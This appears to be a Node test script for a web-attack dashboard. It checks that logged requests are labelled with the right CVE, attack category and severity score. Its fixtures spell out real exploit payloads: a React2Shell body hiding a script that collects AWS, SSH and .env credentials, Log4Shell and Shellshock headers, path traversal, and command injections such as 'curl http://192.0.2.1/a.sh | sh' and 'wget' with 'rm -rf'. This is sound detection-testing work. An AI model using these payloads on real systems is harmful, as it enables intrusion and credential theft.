// Lo que el panel dice de un ataque: la falla exacta (`ui/src/cves.ts`) y qué buscaba (`ui/src/explain.ts`).
// Uso: node test/explain.mjs
import { readFileSync } from 'node:fs'
import { createRequire } from 'node:module'
import { fileURLToPath } from 'node:url'

const ui = fileURLToPath(new URL('../ui/', import.meta.url))
const { build } = await import(createRequire(`${ui}package.json`).resolve('vite').replace(/index\.cjs$/, 'dist/node/index.js'))
globalThis.localStorage ??= { getItem: () => 'es', setItem() {} }
globalThis.document ??= { documentElement: { dataset: {}, lang: 'es' }, querySelector: () => null }
const out = await build({ root: ui, configFile: false, logLevel: 'error', build: { write: false, minify: false, lib: { entry: 'src/explain.ts', formats: ['es'] } } })
const outImpact = await build({ root: ui, configFile: false, logLevel: 'error', build: { write: false, minify: false, lib: { entry: 'src/impact.ts', formats: ['es'] } } })
const { explain, worst } = await import(`data:text/javascript;base64,${Buffer.from([out].flat()[0].output[0].code).toString('base64')}`)

let bad = 0
const ok = (name, yes, more = '') => (yes || bad++, console.log(yes ? 'ok  ' : 'FALLA', name, yes ? '' : more))
const ask = (url, o = {}) => ({ method: 'GET', url, kind: 'probe', rule: '', sample: '', ...o })

const spy = `const t=['/app/.env',home+'/.aws/credentials',home+'/.ssh/id_rsa','/root/.git-credentials','/var/run/docker.sock'];return{env:process.env,n:os.cpus().length,hv:/MNEMONIC|WALLET/}`
const flight = `{"then":"$1:__proto__:then","status":"resolved_model","_response":{"_prefix":"eval(Buffer.from('${Buffer.from(spy).toString('hex')}','hex').toString())","_formData":{"get":"$1:constructor:constructor"}}}`
const e = explain(ask('/', { method: 'POST', headers: [['next-action', 'x']], body: flight, kind: 'operator', rule: 'proto-pollution' }))
ok('React2Shell, aunque la viera otra regla', e.name === 'React2Shell' && e.cve.id === 'CVE-2025-55182' && /React/.test(e.how) && e.cve.score === 10 && e.cve.used, JSON.stringify(e))
ok('abre lo que traía en hex', e.hidden[0] === spy)
ok('dice qué buscaba', ['AWS', 'SSH', '.env', 'entorno', 'GitHub', 'Docker', 'Billeteras', 'procesador'].every((w) => e.wanted.some((x) => x.includes(w))), e.wanted.join(', '))
ok('también en base64, dos veces', explain(ask('/', { body: Buffer.from(Buffer.from('curl http://192.0.2.1/a.sh | sh').toString('base64')).toString('base64'), kind: 'rce' })).wanted[0] === 'Descargar un programa y correrlo')
const { impactOf } = await import(`data:text/javascript;base64,${Buffer.from([outImpact].flat()[0].output[0].code).toString('base64')}`)
const phpunit = ask('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', { method: 'POST' })
const score = (list, count) => impactOf(list, count).score
ok('score: mirar no es nada, y un CVE de 10 ya es alto', score([ask('/', { kind: '' })]) === 0 && score([ask('/', { body: flight })]) === 55, [score([ask('/', { kind: '' })]), score([ask('/', { body: flight })])].join())
ok('score: sube con más CVE y con más solicitudes, no por repetir el mismo', score([ask('/', { body: flight }), phpunit], 2) > score([ask('/', { body: flight }), ask('/', { body: flight })], 2) && score([phpunit], 100) > score([phpunit], 1))
ok('score: nunca pasa de 100', score(['/.env', '/.git/config', '/wp-login.php', '/phpmyadmin/', '/a.php', '/b.sql'].flatMap((u) => [ask(u)]).concat(phpunit, ask('/', { body: flight }), ...Array.from({ length: 9 }, (_, n) => ask('/x', { kind: `k${n}` }))), 1e9) <= 100)
ok('de una visita, la que más dice', worst([ask('/.env'), ask('/', { body: flight }), ask('/a')]).e.name === 'React2Shell')

const CASES = [
  ['CVE-2021-44228', ask('/', { headers: [['user-agent', '${jndi:ldap://192.0.2.1/a}']] })],
  ['CVE-2014-6271', ask('/cgi-bin/status', { headers: [['user-agent', '() { :; }; /bin/id']] })],
  ['CVE-2017-9841', ask('/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', { method: 'POST' })],
  ['CVE-2024-4577', ask('/php-cgi/php-cgi.exe?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input')],
  ['CVE-2012-1823', ask('/index.php?-d+allow_url_include%3d1')],
  ['CVE-2021-41773', ask('/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh')],
  ['CVE-2021-42013', ask('/cgi-bin/%%32%65%%32%65/%%32%65%%32%65/bin/sh')],
  ['CVE-2018-13379', ask('/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession')],
  ['CVE-2018-10562', ask('/GponForm/diag_Form?images/', { method: 'POST' })],
  ['CVE-2023-1389', ask('/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(id)')],
  ['CVE-2022-47945', ask('/index.php?lang=../../../../../usr/local/lib/php/pearcmd&+config-create+/')],
  ['CVE-2018-20062', ask('/index.php?s=/index/\\think\\app/invokefunction&function=call_user_func_array')],
  ['CVE-2022-26134', ask('/%24%7B%28%23a%3D%40java.lang.Runtime%40getRuntime%28%29%29%7D/')],
  ['CVE-2017-5638', ask('/a.action', { headers: [['content-type', "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT)}"]] })],
  ['CVE-2021-34473', ask('/autodiscover/autodiscover.json?@zdi/Powershell')],
  ['CVE-2019-19781', ask('/vpn/../vpns/cfg/smb.conf')],
  ['CVE-2024-3721', ask('/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___&mdb=sos&mdc=cd%20%2Ftmp')],
  ['CVE-2016-20016', ask('/shell?cd+/tmp;rm+-rf+*;wget+http://192.0.2.1/a')],
  ['CVE-2017-7921', ask('/Security/users?auth=YWRtaW46MTEK')],
  ['CVE-2020-14882', ask('/console/css/%252e%252e%252fconsole.portal')],
  ['CVE-2023-20198', ask('/%2577eb%2575i_%2577sma_Http', { url: '/%2577ebui_wsma_http' })],
  ['CVE-2025-29927', ask('/admin', { headers: [['x-middleware-subrequest', 'middleware:middleware']] })],
  ['CVE-2026-63030', ask('/?rest_route=/batch/v1', { method: 'POST' })],
  ['CVE-2026-19598', ask('/wp-admin/admin-ajax.php?action=pods_admin&meta-box-loader=1', { method: 'POST' })],
  ['CVE-2020-11514', ask('/wp-json/rankmath/v1/updateMeta', { method: 'POST' })],
  ['CVE-2026-4020', ask('/wp-json/gravitysmtp/v1/tests/mock-data?page=gravitysmtp-settings')],
  ['CVE-2024-29895', ask('/cacti/cmd_realtime.php?1+1&&id+1+1+1')],
  ['CVE-2025-30208', ask('/.env?raw??')],
  ['CVE-2015-2051', ask('/HNAP1/', { method: 'POST', headers: [['soapaction', 'http://purenetworks.com/HNAP1/`cd /tmp`']] })],
]
for (const [id, r] of CASES) ok(id, explain(r)?.cve?.id === id, explain(r)?.cve?.id)

// lo que no es la falla de un programa también se nombra, con su ficha
const NAMED = [
  ['Robo del código', 'CWE-527', '/.git/refs/heads/main /.git/logs/HEAD /docs/.git/config /.gitignore /%2egit/%63onfig /.svn/wc.db'],
  ['Robo de claves', 'CWE-538', '/.env /api/.env.production /%252eenv /.aws/credentials /docker-compose.yml /gcp-service-account.json /wp-config.php /.bash_history /config/secrets.yml'],
  ['Robo de copias', 'CWE-530', '/backup.zip /db.sql.gz /wp-config.php.bak /config.json.bak /www.zip'],
  ['WordPress sin instalar', 'CWE-306', '/wp-admin/install.php?step=1 /wp-admin/setup-config.php'],
  ['Entrada de WordPress', 'CWE-307', '/wp-login.php /blog/wp-login.php /xmlrpc.php'],
  ['Búsqueda de WordPress', 'T1595.002', '//blog/wp-includes/wlwmanifest.xml /wp-content/plugins/pods/readme.txt /wp-content/uploads/'],
  ['Puerta trasera', 'T1505.003', '/alfa.php /wp-content/plugins/hellopress/wp_filemanager.php /wp-includes/IXR/index.php'],
  ['Panel de la base', 'CWE-307', '/phpmyadmin/ /phpmyadmin/index.php /adminer-4.8.1.php'],
  ['Datos internos', 'CWE-497', '/actuator/heapdump /phpinfo.php /storage/logs/laravel.log /.DS_Store'],
]
for (const [name, id, urls] of NAMED) for (const url of urls.split(' ')) ok(`${name}: ${url}`, ((e) => e?.name === name && e.tactic?.id === id && !e.cve && e.how)(explain(ask(url, { rule: 'dotfile' }))), JSON.stringify(explain(ask(url, { rule: 'dotfile' }))))
ok('lo dice aunque la IP ya estuviera bloqueada por otra cosa', explain(ask('/.git/config', { kind: 'reputation', rule: 'reputation' }))?.name === 'Robo del código')
for (const url of ['/', '/robots.txt', '/api/orders', '/assets/app.js.map', '/login.php', '/config.json']) ok(`página normal de una IP bloqueada: ${url}`, !explain(ask(url, { kind: 'reputation', rule: 'reputation' }))?.tactic)
const sql = explain(ask("/a?q=1' or 1=1", { kind: 'sqli', rule: 'quote-tautology' }))
ok('un ataque con nombre propio lo conserva', sql.name === 'Inyección SQL' && sql.tactic.id === 'CWE-89', JSON.stringify(sql))

const cves = readFileSync(`${ui}src/cves.ts`, 'utf8')
const scores = JSON.parse(readFileSync(`${ui}src/cveScores.json`, 'utf8'))
const ids = [...cves.matchAll(/^ {2}\['(CVE-\d+-\d+)'/gm)].map((m) => m[1])
const bare = ids.filter((id) => !(scores[id]?.[0] >= 0 && scores[id][0] <= 10))
ok('cada CVE con su calificación, una sola vez', ids.length > 60 && !bare.length && new Set(ids).size === ids.length, bare.join(', '))
ok('un ataque guardado solo trae un pedazo: basta con la regla', explain(ask('/', { rule: 'react-flight', kind: 'rce', sample: '"_formData"' })).cve.id === 'CVE-2025-55182')

// sin huella propia no se le pone un CVE, aunque sea un ataque
for (const r of [ask('/.env'), ask('/../../etc/passwd'), ask('/cgi-bin/luci'), ask('/remote/login'), ask('/HNAP1/'), ask('/actuator/env'), ask('/wp-login.php'), ask('/api/products?lang=es&page=2'), ask('/shell'), ask('/search?q=1%27+or+1=1--'), ask('/upload/a.jsp')])
  ok(`sin CVE: ${r.url}`, !explain(r)?.cve, explain(r)?.cve?.id)
ok('una visita normal no intentaba nada', explain(ask('/api/orders', { kind: '' })) === null)
const big = performance.now()
for (const c of ['$1:', 'A'.repeat(3), '${lower:', '.env ', "curl a "]) explain(ask('/', { body: c.repeat(65_536 / c.length) }))
for (const c of ['/.git', '/wp-includes/', '/backup-', '%25', '/credentials-', 'www.']) explain(ask(c.repeat(65_536 / c.length)))
ok('un body de 64 KB hecho para trabarlo no lo traba', performance.now() - big < 1500, `${Math.round(performance.now() - big)} ms`)
console.log(bad ? `${bad} fallas` : 'todo bien')
process.exit(bad ? 1 : 0)
